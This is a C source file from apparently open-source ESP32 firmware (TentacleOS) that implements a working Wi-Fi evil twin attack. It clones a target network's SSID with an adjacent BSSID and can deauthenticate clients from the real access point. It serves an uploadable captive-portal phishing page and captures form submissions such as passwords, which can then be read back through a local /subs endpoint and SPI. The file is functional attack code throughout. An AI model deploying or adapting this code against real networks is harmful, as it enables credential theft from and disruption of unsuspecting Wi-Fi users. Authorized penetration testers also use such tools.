// Copyright (c) 2025 HIGH CODE LLC
//
// TentacleOS is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// TentacleOS is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with TentacleOS. If not, see <https://www.gnu.org/licenses/>.

#include "evil_twin.h"

#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_heap_caps.h"
#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "freertos/task.h"

#include "sys_prio.h"

#include "cJSON.h"
#include "captive_portal_service.h"
#include "http_server_service.h"
#include "session_manager.h"
#include "spi_protocol.h"
#include "storage_assets.h"
#include "tos_flash_paths.h"
#include "wifi_deauther.h"
#include "wifi_service.h"

static const char *TAG = "EVIL_TWIN";

#define PATH_HTML_INDEX             FLASH_CAPTIVE_HTML_INDEX
#define PATH_HTML_THANKS            FLASH_CAPTIVE_HTML_THANKS
#define TMPL_SLOT_COUNT             2U
#define TMPL_BUF_MAX                SPI_WIFI_EVIL_TWIN_TMPL_MAX_SIZE
#define STORAGE_MUTEX_TIMEOUT_MS    5000U
#define ATTACK_START_DELAY_MS       1000U
#define MAX_SUBMISSIONS             32U
#define SUBMISSION_FIELD_MAX        16U
#define SUBMISSION_KEY_MAX          64U
#define SUBMISSION_VALUE_MAX        256U
#define SUBMISSION_PAIR_MAX         1024U
#define SUBMISSION_JSON_MAX         2048U
#define POST_BODY_MAX               4096U
#define TEMPLATE_PATH_MAX           128U
#define SSID_BUF_MAX                33U
#define CONTENT_TYPE_HTML_UTF8      "text/html; charset=utf-8"
#define CONTENT_TYPE_JSON_UTF8      "application/json; charset=utf-8"
#define CACHE_CTRL_NO_STORE         "no-cache, no-store, must-revalidate"
#define START_TASK_STACK_BYTES      4096U
#define THANK_YOU_AUTO_CLOSE_SCRIPT "<script>setTimeout(function(){window.close();},3000);</script>"

typedef struct {
  char *buf;
  size_t size;
  size_t offset;
} evil_twin_slot_t;

typedef struct {
  uint8_t remaining;
  uint8_t min_cont;
  uint8_t max_cont;
} evil_twin_utf8_validator_t;

typedef struct {
  char *items[MAX_SUBMISSIONS];
  size_t lengths[MAX_SUBMISSIONS];
  size_t count;
} evil_twin_submission_list_t;

typedef struct {
  char ssid[SSID_BUF_MAX];
  char template_path[TEMPLATE_PATH_MAX];
  uint8_t bssid[SPI_WIFI_EVIL_TWIN_BSSID_LEN];
  bool has_bssid;
  uint8_t channel;
  uint32_t generation;
} evil_twin_start_task_arg_t;

static portMUX_TYPE s_init_lock = portMUX_INITIALIZER_UNLOCKED;
static SemaphoreHandle_t s_storage_mutex = NULL;
static char s_current_template_path[TEMPLATE_PATH_MAX] = PATH_HTML_INDEX;
static evil_twin_submission_list_t *s_submissions = NULL;

static evil_twin_slot_t s_slots[TMPL_SLOT_COUNT];
static uint8_t s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;

static portMUX_TYPE s_attack_state_lock = portMUX_INITIALIZER_UNLOCKED;
static uint32_t s_attack_generation = 0U;
static uint32_t s_running_generation = 0U;

static bool ensure_storage_mutex(void);
static void free_slot_locked(uint8_t slot);
static void free_submissions_locked(void);
static bool utf8_feed(evil_twin_utf8_validator_t *state, const uint8_t *buf, size_t len);
static bool utf8_finish(const evil_twin_utf8_validator_t *state);
static bool template_is_valid_utf8(const char *buf, size_t size);
static int hex_value(char ch);
static void url_decode(const char *src, char *out_dst, size_t dst_size);
static bool
build_submission_json(const char *body, size_t body_len, char **out_json, size_t *out_len);
static bool record_submission_locked(const char *submission_json, size_t submission_len);
static esp_err_t send_portal_html(httpd_req_t *req, uint8_t slot, const char *fallback_path);
static esp_err_t submit_post_handler(httpd_req_t *req);
static esp_err_t submissions_get_handler(httpd_req_t *req);
static esp_err_t captive_portal_get_handler(httpd_req_t *req);
static esp_err_t start_evil_twin_portal(void);
static bool evil_twin_claim_start_generation(uint32_t generation);
static bool evil_twin_release_start_generation(uint32_t generation);
static esp_err_t
send_portal_html_response(httpd_req_t *req, const char *html, size_t size, bool auto_close);

esp_err_t evil_twin_start_attack(const char *ssid) {
  return evil_twin_start_attack_with_bssid(ssid, NULL);
}

esp_err_t evil_twin_start_attack_with_bssid(const char *ssid, const uint8_t *bssid) {
  return evil_twin_start_attack_with_template_bssid(ssid, PATH_HTML_INDEX, bssid);
}

esp_err_t evil_twin_start_attack_with_template(const char *ssid, const char *template_path) {
  return evil_twin_start_attack_with_template_bssid(ssid, template_path, NULL);
}

// Bringing the portal up (Wi-Fi stop/AP switch + settle delay + DNS/HTTP start)
// takes ~1.5 s. Running it inline in the SPI dispatch blocks the bridge that long
// and the P4's start command times out, so it never heartbeats and the session
// watchdog tears the portal down. Do the heavy start on a task so the dispatch
// returns immediately with the session id.
static void evil_twin_start_task(void *arg) {
  evil_twin_start_task_arg_t *start_arg = (evil_twin_start_task_arg_t *)arg;
  if (start_arg == NULL) {
    vTaskDelete(NULL);
    return;
  }
  if (evil_twin_claim_start_generation(start_arg->generation)) {
    esp_err_t start_error = evil_twin_start_attack_with_template_bssid_channel(
        start_arg->ssid,
        start_arg->template_path[0] ? start_arg->template_path : NULL,
        start_arg->has_bssid ? start_arg->bssid : NULL,
        start_arg->channel);
    if (start_error != ESP_OK)
      (void)session_manager_stop_active();
    if (evil_twin_release_start_generation(start_arg->generation)) {
      captive_portal_service_stop();
      wifi_service_stop_hotspot();
    }
  }
  free(start_arg);
  vTaskDelete(NULL);
}

esp_err_t evil_twin_start_attack_async(const char *ssid, const char *template_path) {
  return evil_twin_start_attack_async_with_bssid(ssid, template_path, NULL);
}

esp_err_t evil_twin_start_attack_async_with_bssid(const char *ssid,
                                                  const char *template_path,
                                                  const uint8_t *bssid) {
  return evil_twin_start_attack_async_with_bssid_channel(ssid, template_path, bssid, 0);
}

esp_err_t evil_twin_start_attack_async_with_bssid_channel(const char *ssid,
                                                          const char *template_path,
                                                          const uint8_t *bssid,
                                                          uint8_t channel) {
  if (ssid == NULL || ssid[0] == '\0')
    return ESP_ERR_INVALID_ARG;
  evil_twin_start_task_arg_t *start_arg = calloc(1U, sizeof(*start_arg));
  if (start_arg == NULL) {
    ESP_LOGE(TAG, "Failed to allocate Evil Twin start task context");
    return ESP_ERR_NO_MEM;
  }
  strncpy(start_arg->ssid, ssid, sizeof(start_arg->ssid) - 1U);
  if (template_path != NULL) {
    strncpy(start_arg->template_path, template_path, sizeof(start_arg->template_path) - 1U);
  }
  start_arg->has_bssid = bssid != NULL;
  if (start_arg->has_bssid)
    memcpy(start_arg->bssid, bssid, SPI_WIFI_EVIL_TWIN_BSSID_LEN);
  start_arg->channel = channel;
  portENTER_CRITICAL(&s_attack_state_lock);
  start_arg->generation = ++s_attack_generation;
  portEXIT_CRITICAL(&s_attack_state_lock);
  if (xTaskCreatePinnedToCore(evil_twin_start_task,
                              "evil_start",
                              START_TASK_STACK_BYTES,
                              start_arg,
                              SYS_PRIO_SERVICE_LO,
                              NULL,
                              SYS_CORE_MAIN) != pdPASS) {
    ESP_LOGE(TAG, "Failed to create Evil Twin start task");
    free(start_arg);
    return ESP_ERR_NO_MEM;
  }
  return ESP_OK;
}

esp_err_t evil_twin_start_attack_with_template_bssid(const char *ssid,
                                                     const char *template_path,
                                                     const uint8_t *bssid) {
  return evil_twin_start_attack_with_template_bssid_channel(ssid, template_path, bssid, 0);
}

esp_err_t evil_twin_start_attack_with_template_bssid_channel(const char *ssid,
                                                             const char *template_path,
                                                             const uint8_t *bssid,
                                                             uint8_t channel) {
  if (ssid == NULL || ssid[0] == '\0')
    return ESP_ERR_INVALID_ARG;
  if (!ensure_storage_mutex()) {
    ESP_LOGE(TAG, "Failed to create storage mutex");
    return ESP_ERR_NO_MEM;
  }
  ESP_LOGI(TAG, "Starting Evil Twin: %s", ssid);

  if (!storage_assets_is_mounted()) {
    storage_assets_init();
  }

  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    const char *path =
        (template_path != NULL && template_path[0] != '\0') ? template_path : PATH_HTML_INDEX;
    strncpy(s_current_template_path, path, sizeof(s_current_template_path) - 1);
    s_current_template_path[sizeof(s_current_template_path) - 1] = '\0';
    free_submissions_locked();
    xSemaphoreGive(s_storage_mutex);
  }

  uint8_t portal_bssid[SPI_WIFI_EVIL_TWIN_BSSID_LEN];
  const uint8_t *hotspot_bssid = NULL;
  if (bssid != NULL) {
    const size_t last_index = sizeof(portal_bssid) - 1;
    memcpy(portal_bssid, bssid, sizeof(portal_bssid));
    portal_bssid[last_index] = bssid[last_index] == 0 ? 1 : bssid[last_index] - 1;
    hotspot_bssid = portal_bssid;
  }
  esp_err_t wifi_err =
      wifi_service_change_to_hotspot_with_bssid_and_channel(ssid, hotspot_bssid, channel);
  if (wifi_err != ESP_OK) {
    ESP_LOGE(TAG, "Failed to start Evil Twin hotspot: %s", esp_err_to_name(wifi_err));
    return wifi_err;
  }
  vTaskDelay(pdMS_TO_TICKS(ATTACK_START_DELAY_MS));

  esp_err_t portal_err = start_evil_twin_portal();
  if (portal_err != ESP_OK) {
    ESP_LOGE(TAG, "Failed to start captive portal: %s", esp_err_to_name(portal_err));
    wifi_service_stop_hotspot();
    return portal_err;
  }
  if (bssid != NULL && channel != 0) {
    wifi_ap_record_t target = {0};
    memcpy(target.bssid, bssid, SPI_WIFI_EVIL_TWIN_BSSID_LEN);
    target.primary = channel;
    if (!wifi_deauther_start(&target, WIFI_DEAUTHER_TYPE_AUTO, true)) {
      ESP_LOGE(TAG, "Failed to start periodic Evil Twin deauth");
      captive_portal_service_stop();
      wifi_service_stop_hotspot();
      return ESP_ERR_INVALID_STATE;
    }
    ESP_LOGI(TAG, "Periodic Evil Twin deauth enabled on channel %u", channel);
  }
  ESP_LOGI(TAG, "Attack active and Mutex ready.");
  return ESP_OK;
}

void evil_twin_stop_attack(void) {
  portENTER_CRITICAL(&s_attack_state_lock);
  s_attack_generation++;
  portEXIT_CRITICAL(&s_attack_state_lock);
  wifi_deauther_stop();
  captive_portal_service_stop();
  wifi_service_stop_hotspot();
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    for (uint8_t slot = 0; slot < TMPL_SLOT_COUNT; ++slot)
      free_slot_locked(slot);
    s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;
    free_submissions_locked();
    xSemaphoreGive(s_storage_mutex);
  }
  ESP_LOGI(TAG, "Evil Twin logic stopped.");
}

static bool evil_twin_claim_start_generation(uint32_t generation) {
  portENTER_CRITICAL(&s_attack_state_lock);
  bool can_start = s_attack_generation == generation;
  if (can_start)
    s_running_generation = generation;
  portEXIT_CRITICAL(&s_attack_state_lock);
  return can_start;
}

static bool evil_twin_release_start_generation(uint32_t generation) {
  portENTER_CRITICAL(&s_attack_state_lock);
  bool owns_start = s_running_generation == generation;
  bool should_cleanup = owns_start && s_attack_generation != generation;
  if (owns_start)
    s_running_generation = 0U;
  portEXIT_CRITICAL(&s_attack_state_lock);
  return should_cleanup;
}

void evil_twin_reset_submissions(void) {
  if (!ensure_storage_mutex())
    return;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    free_submissions_locked();
    xSemaphoreGive(s_storage_mutex);
  }
}

size_t evil_twin_get_submission_count(void) {
  size_t count = 0;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    if (s_submissions != NULL)
      count = s_submissions->count;
    xSemaphoreGive(s_storage_mutex);
  }
  return count;
}

esp_err_t evil_twin_get_submission_chunk(size_t index,
                                         size_t offset,
                                         uint8_t *out,
                                         size_t capacity,
                                         size_t *out_len,
                                         size_t *out_total_size) {
  if (out == NULL || capacity == 0 || out_len == NULL || out_total_size == NULL)
    return ESP_ERR_INVALID_ARG;
  *out_len = 0;
  *out_total_size = 0;
  if (!ensure_storage_mutex())
    return ESP_ERR_NO_MEM;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;
  if (s_submissions == NULL || index >= s_submissions->count) {
    xSemaphoreGive(s_storage_mutex);
    return ESP_ERR_NOT_FOUND;
  }
  size_t total_size = s_submissions->lengths[index];
  if (offset >= total_size) {
    xSemaphoreGive(s_storage_mutex);
    return ESP_ERR_INVALID_ARG;
  }
  size_t remaining = total_size - offset;
  size_t copy_size = (remaining < capacity) ? remaining : capacity;
  memcpy(out, s_submissions->items[index] + offset, copy_size);
  *out_len = copy_size;
  *out_total_size = total_size;
  xSemaphoreGive(s_storage_mutex);
  return ESP_OK;
}

esp_err_t evil_twin_tmpl_begin(uint16_t total_size) {
  return evil_twin_tmpl_begin_slot(total_size, SPI_WIFI_EVIL_TWIN_TMPL_INDEX);
}

esp_err_t evil_twin_tmpl_begin_slot(uint16_t total_size, uint8_t slot) {
  size_t template_size = total_size;
  if (slot >= TMPL_SLOT_COUNT || template_size == 0U || template_size > TMPL_BUF_MAX) {
    ESP_LOGE(TAG, "Template begin invalid: slot=%u size=%u", slot, total_size);
    return ESP_ERR_INVALID_ARG;
  }
  if (!ensure_storage_mutex())
    return ESP_ERR_NO_MEM;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;

  free_slot_locked(slot);
  char *buf = heap_caps_malloc(template_size + 1U, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (buf == NULL) {
    xSemaphoreGive(s_storage_mutex);
    ESP_LOGE(TAG, "Failed to allocate %u bytes in PSRAM for template slot %u", total_size, slot);
    return ESP_ERR_NO_MEM;
  }
  buf[0] = '\0';
  s_slots[slot].buf = buf;
  s_slots[slot].size = template_size;
  s_slots[slot].offset = 0;
  s_active_slot = slot;
  xSemaphoreGive(s_storage_mutex);

  ESP_LOGI(TAG, "Template upload started: slot=%u size=%u bytes", slot, total_size);
  return ESP_OK;
}

esp_err_t evil_twin_tmpl_chunk(const uint8_t *data, uint8_t len) {
  if (data == NULL || len == 0)
    return ESP_ERR_INVALID_ARG;
  if (!ensure_storage_mutex())
    return ESP_ERR_INVALID_STATE;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;

  evil_twin_slot_t *slot = &s_slots[s_active_slot];
  if (slot->buf == NULL || slot->size == 0) {
    xSemaphoreGive(s_storage_mutex);
    return ESP_ERR_INVALID_STATE;
  }
  if (len > slot->size - slot->offset) {
    xSemaphoreGive(s_storage_mutex);
    ESP_LOGE(TAG, "Template chunk overflow: slot=%u len=%u", s_active_slot, len);
    return ESP_ERR_INVALID_SIZE;
  }

  memcpy(slot->buf + slot->offset, data, len);
  slot->offset += len;
  if (slot->offset == slot->size) {
    slot->buf[slot->size] = '\0';
    if (!template_is_valid_utf8(slot->buf, slot->size)) {
      ESP_LOGE(TAG, "Template upload rejected: invalid UTF-8 or embedded NUL");
      free_slot_locked(s_active_slot);
      xSemaphoreGive(s_storage_mutex);
      return ESP_ERR_INVALID_ARG;
    }
    ESP_LOGI(TAG,
             "Template upload complete: slot=%u size=%u bytes",
             s_active_slot,
             (unsigned)slot->size);
  }
  xSemaphoreGive(s_storage_mutex);
  return ESP_OK;
}

esp_err_t evil_twin_tmpl_clear(uint8_t slot) {
  if (slot > SPI_WIFI_EVIL_TWIN_TMPL_ALL)
    return ESP_ERR_INVALID_ARG;
  if (!ensure_storage_mutex())
    return ESP_ERR_NO_MEM;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;

  if (slot == SPI_WIFI_EVIL_TWIN_TMPL_ALL) {
    for (uint8_t i = 0; i < TMPL_SLOT_COUNT; ++i)
      free_slot_locked(i);
    s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;
  } else {
    free_slot_locked(slot);
    if (s_active_slot == slot)
      s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;
  }
  xSemaphoreGive(s_storage_mutex);
  return ESP_OK;
}

static bool ensure_storage_mutex(void) {
  SemaphoreHandle_t created = NULL;
  portENTER_CRITICAL(&s_init_lock);
  bool needs_create = (s_storage_mutex == NULL);
  portEXIT_CRITICAL(&s_init_lock);
  if (!needs_create)
    return true;

  created = xSemaphoreCreateMutex();
  if (created == NULL)
    return false;

  portENTER_CRITICAL(&s_init_lock);
  if (s_storage_mutex == NULL) {
    s_storage_mutex = created;
    created = NULL;
  }
  portEXIT_CRITICAL(&s_init_lock);

  if (created != NULL)
    vSemaphoreDelete(created);
  return true;
}

static void free_slot_locked(uint8_t slot) {
  if (slot >= TMPL_SLOT_COUNT)
    return;
  if (s_slots[slot].buf != NULL) {
    free(s_slots[slot].buf);
    s_slots[slot].buf = NULL;
  }
  s_slots[slot].size = 0;
  s_slots[slot].offset = 0;
}

static void free_submissions_locked(void) {
  if (s_submissions != NULL) {
    for (size_t index = 0; index < s_submissions->count; index++)
      free(s_submissions->items[index]);
    free(s_submissions);
    s_submissions = NULL;
  }
}

static bool utf8_feed(evil_twin_utf8_validator_t *state, const uint8_t *buf, size_t len) {
  for (size_t i = 0; i < len; ++i) {
    uint8_t byte = buf[i];
    if (byte == 0x00U)
      return false;

    if (state->remaining > 0U) {
      if (byte < state->min_cont || byte > state->max_cont)
        return false;
      state->remaining--;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
      continue;
    }

    if (byte <= 0x7FU) {
      continue;
    }
    if (byte >= 0xC2U && byte <= 0xDFU) {
      state->remaining = 1U;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
    } else if (byte == 0xE0U) {
      state->remaining = 2U;
      state->min_cont = 0xA0U;
      state->max_cont = 0xBFU;
    } else if ((byte >= 0xE1U && byte <= 0xECU) || byte == 0xEEU || byte == 0xEFU) {
      state->remaining = 2U;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
    } else if (byte == 0xEDU) {
      state->remaining = 2U;
      state->min_cont = 0x80U;
      state->max_cont = 0x9FU;
    } else if (byte == 0xF0U) {
      state->remaining = 3U;
      state->min_cont = 0x90U;
      state->max_cont = 0xBFU;
    } else if (byte >= 0xF1U && byte <= 0xF3U) {
      state->remaining = 3U;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
    } else if (byte == 0xF4U) {
      state->remaining = 3U;
      state->min_cont = 0x80U;
      state->max_cont = 0x8FU;
    } else {
      return false;
    }
  }
  return true;
}

static bool utf8_finish(const evil_twin_utf8_validator_t *state) {
  return state->remaining == 0U;
}

static bool template_is_valid_utf8(const char *buf, size_t size) {
  if (buf == NULL || size == 0U)
    return false;
  evil_twin_utf8_validator_t state = {0U, 0x80U, 0xBFU};
  return utf8_feed(&state, (const uint8_t *)buf, size) && utf8_finish(&state);
}

static int hex_value(char ch) {
  if (ch >= '0' && ch <= '9')
    return ch - '0';
  if (ch >= 'a' && ch <= 'f')
    return 10 + (ch - 'a');
  if (ch >= 'A' && ch <= 'F')
    return 10 + (ch - 'A');
  return -1;
}

static void url_decode(const char *src, char *out_dst, size_t dst_size) {
  if (src == NULL || out_dst == NULL || dst_size == 0)
    return;
  size_t out_pos = 0;
  for (size_t i = 0; src[i] != '\0' && out_pos + 1 < dst_size; ++i) {
    if (src[i] == '+') {
      out_dst[out_pos++] = ' ';
    } else if (src[i] == '%' && src[i + 1] != '\0' && src[i + 2] != '\0') {
      int hi = hex_value(src[i + 1]);
      int lo = hex_value(src[i + 2]);
      if (hi >= 0 && lo >= 0) {
        out_dst[out_pos++] = (char)((hi << 4) | lo);
        i += 2;
      } else {
        out_dst[out_pos++] = src[i];
      }
    } else {
      out_dst[out_pos++] = src[i];
    }
  }
  out_dst[out_pos] = '\0';
}

static bool record_submission_locked(const char *submission_json, size_t submission_len) {
  if (submission_json == NULL || submission_len == 0 || submission_len > SUBMISSION_JSON_MAX)
    return false;
  if (s_submissions == NULL) {
    s_submissions =
        heap_caps_calloc(1, sizeof(*s_submissions), MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
    if (s_submissions == NULL) {
      ESP_LOGE(TAG, "Failed to allocate submission buffer in PSRAM");
      return false;
    }
  }
  if (s_submissions->count >= MAX_SUBMISSIONS) {
    ESP_LOGW(TAG, "Submission buffer full (%u records)", MAX_SUBMISSIONS);
    return false;
  }
  char *copy = heap_caps_malloc(submission_len + 1U, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (copy == NULL) {
    ESP_LOGE(TAG, "Failed to allocate submission in PSRAM");
    return false;
  }
  memcpy(copy, submission_json, submission_len);
  copy[submission_len] = '\0';
  s_submissions->items[s_submissions->count] = copy;
  s_submissions->lengths[s_submissions->count] = submission_len;
  s_submissions->count++;
  return true;
}

static bool
build_submission_json(const char *body, size_t body_len, char **out_json, size_t *out_len) {
  if (body == NULL || body_len == 0 || out_json == NULL || out_len == NULL)
    return false;
  *out_json = NULL;
  *out_len = 0;

  cJSON *fields = cJSON_CreateObject();
  if (fields == NULL)
    return false;

  size_t field_count = 0;
  size_t offset = 0;
  bool is_valid = true;
  while (offset < body_len && field_count < SUBMISSION_FIELD_MAX) {
    size_t end = offset;
    while (end < body_len && body[end] != '&')
      end++;
    size_t pair_len = end - offset;
    if (pair_len == 0 || pair_len >= SUBMISSION_PAIR_MAX) {
      is_valid = false;
      break;
    }

    char pair[SUBMISSION_PAIR_MAX];
    memcpy(pair, body + offset, pair_len);
    pair[pair_len] = '\0';
    char *equals = strchr(pair, '=');
    if (equals == NULL || equals == pair) {
      is_valid = false;
      break;
    }
    *equals = '\0';
    char key[SUBMISSION_KEY_MAX];
    char value[SUBMISSION_VALUE_MAX];
    url_decode(pair, key, sizeof(key));
    url_decode(equals + 1, value, sizeof(value));
    if (key[0] == '\0' || cJSON_AddStringToObject(fields, key, value) == NULL) {
      is_valid = false;
      break;
    }
    field_count++;
    offset = (end < body_len) ? end + 1U : end;
  }
  if (offset < body_len || field_count == 0)
    is_valid = false;

  if (is_valid) {
    char *json = cJSON_PrintUnformatted(fields);
    if (json != NULL) {
      size_t json_len = strlen(json);
      if (json_len > 0 && json_len <= SUBMISSION_JSON_MAX) {
        *out_json = json;
        *out_len = json_len;
      } else {
        free(json);
      }
    }
  }
  cJSON_Delete(fields);
  return *out_json != NULL;
}

static esp_err_t send_portal_html(httpd_req_t *req, uint8_t slot, const char *fallback_path) {
  httpd_resp_set_type(req, CONTENT_TYPE_HTML_UTF8);
  httpd_resp_set_hdr(req, "Connection", "close");
  httpd_resp_set_hdr(req, "Cache-Control", CACHE_CTRL_NO_STORE);

  char path_copy[TEMPLATE_PATH_MAX] = PATH_HTML_INDEX;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    if (slot < TMPL_SLOT_COUNT && s_slots[slot].buf != NULL && s_slots[slot].size > 0 &&
        s_slots[slot].offset >= s_slots[slot].size) {
      esp_err_t err = send_portal_html_response(
          req, s_slots[slot].buf, s_slots[slot].size, slot == SPI_WIFI_EVIL_TWIN_TMPL_THANKS);
      xSemaphoreGive(s_storage_mutex);
      return err;
    }
    if (fallback_path != NULL && fallback_path[0] != '\0') {
      strncpy(path_copy, fallback_path, sizeof(path_copy) - 1);
      path_copy[sizeof(path_copy) - 1] = '\0';
    } else {
      strncpy(path_copy, s_current_template_path, sizeof(path_copy) - 1);
      path_copy[sizeof(path_copy) - 1] = '\0';
    }
    xSemaphoreGive(s_storage_mutex);
  } else if (fallback_path != NULL && fallback_path[0] != '\0') {
    strncpy(path_copy, fallback_path, sizeof(path_copy) - 1);
    path_copy[sizeof(path_copy) - 1] = '\0';
  }

  size_t size = 0;
  char *html = (char *)storage_assets_load_file(path_copy, &size);
  if (html != NULL) {
    esp_err_t err =
        send_portal_html_response(req, html, size, slot == SPI_WIFI_EVIL_TWIN_TMPL_THANKS);
    free(html);
    return err;
  }
  http_service_send_error(req, HTTP_STATUS_NOT_FOUND_404, "Portal HTML not found");
  return ESP_FAIL;
}

static esp_err_t
send_portal_html_response(httpd_req_t *req, const char *html, size_t size, bool auto_close) {
  if (!auto_close)
    return http_service_send_response(req, html, (ssize_t)size);

  const char *script = THANK_YOU_AUTO_CLOSE_SCRIPT;
  size_t script_size = strlen(script);
  if (size > SIZE_MAX - script_size - 1U)
    return http_service_send_error(req, HTTP_STATUS_INTERNAL_ERROR_500, "Portal HTML too large");

  size_t response_size = size + script_size;
  char *response = heap_caps_malloc(response_size + 1U, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (response == NULL) {
    ESP_LOGE(TAG, "Failed to allocate thank-you response");
    return http_service_send_error(req, HTTP_STATUS_INTERNAL_ERROR_500, "Portal unavailable");
  }
  memcpy(response, html, size);
  memcpy(response + size, script, script_size);
  response[response_size] = '\0';

  esp_err_t err = http_service_send_response(req, response, (ssize_t)response_size);
  heap_caps_free(response);
  return err;
}

static esp_err_t submit_post_handler(httpd_req_t *req) {
  char *buf = NULL;
  char *submission_json = NULL;
  esp_err_t result = ESP_FAIL;
  size_t total = 0;
  if (req == NULL || req->content_len <= 0 || (size_t)req->content_len > POST_BODY_MAX)
    return http_service_send_error(req, HTTP_STATUS_BAD_REQUEST_400, "Submission too large");
  size_t expected = (size_t)req->content_len;
  buf = heap_caps_malloc(expected + 1U, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (buf == NULL) {
    ESP_LOGE(TAG, "Failed to allocate POST body in PSRAM");
    return http_service_send_error(req, HTTP_STATUS_INTERNAL_ERROR_500, "Submission unavailable");
  }
  while (total < expected) {
    int ret = httpd_req_recv(req, buf + total, expected - total);
    if (ret == HTTPD_SOCK_ERR_TIMEOUT)
      continue;
    if (ret <= 0)
      break;
    total += (size_t)ret;
  }
  if (total != expected)
    goto cleanup;
  buf[total] = '\0';

  size_t submission_len = 0;
  if (!build_submission_json(buf, total, &submission_json, &submission_len)) {
    result = http_service_send_error(req, HTTP_STATUS_BAD_REQUEST_400, "Invalid submission");
    goto cleanup;
  }
  bool stored = false;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    stored = record_submission_locked(submission_json, submission_len);
    xSemaphoreGive(s_storage_mutex);
  }
  if (!stored) {
    result = http_service_send_error(req, HTTP_STATUS_INTERNAL_ERROR_500, "Submission buffer full");
    goto cleanup;
  }
  ESP_LOGI(TAG, "Submission captured in PSRAM (%u bytes)", (unsigned)submission_len);
  result = send_portal_html(req, SPI_WIFI_EVIL_TWIN_TMPL_THANKS, PATH_HTML_THANKS);

cleanup:
  free(submission_json);
  free(buf);
  return result;
}

static esp_err_t submissions_get_handler(httpd_req_t *req) {
  if (!http_service_request_is_loopback(req))
    return http_service_send_error(req, HTTP_STATUS_FORBIDDEN_403, "Local access required");
  httpd_resp_set_type(req, CONTENT_TYPE_JSON_UTF8);
  httpd_resp_set_hdr(req, "Connection", "close");
  httpd_resp_set_hdr(req, "Cache-Control", CACHE_CTRL_NO_STORE);

  char *json_str = NULL;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    if (s_submissions != NULL && s_submissions->count > 0) {
      cJSON *root = cJSON_CreateArray();
      if (root != NULL) {
        for (size_t i = 0; i < s_submissions->count; ++i) {
          cJSON *entry = cJSON_Parse(s_submissions->items[i]);
          if (entry != NULL)
            cJSON_AddItemToArray(root, entry);
        }
        json_str = cJSON_PrintUnformatted(root);
        cJSON_Delete(root);
      }
    }
    xSemaphoreGive(s_storage_mutex);
  }

  if (json_str != NULL) {
    esp_err_t err = http_service_send_response(req, json_str, HTTPD_RESP_USE_STRLEN);
    free(json_str);
    return err;
  }

  return http_service_send_response(req, "[]", HTTPD_RESP_USE_STRLEN);
}

static esp_err_t captive_portal_get_handler(httpd_req_t *req) {
  char host[64] = {0};
  httpd_req_get_hdr_value_str(req, "Host", host, sizeof(host));
  ESP_LOGI(TAG, "http: GET %s host=%s -> portal 200", req->uri, host);

  return send_portal_html(req, SPI_WIFI_EVIL_TWIN_TMPL_INDEX, NULL);
}

static esp_err_t start_evil_twin_portal(void) {
  static const httpd_uri_t routes[] = {
      {.uri = "/submit", .method = HTTP_POST, .handler = submit_post_handler},
      {.uri = "/subs", .method = HTTP_GET, .handler = submissions_get_handler},
      {.uri = "/", .method = HTTP_GET, .handler = captive_portal_get_handler},
  };
  const captive_portal_service_config_t config = {
      .routes = routes,
      .route_count = sizeof(routes) / sizeof(routes[0]),
      .portal_handler = captive_portal_get_handler,
      .portal_path = "/",
  };
  return captive_portal_service_start(&config);
}
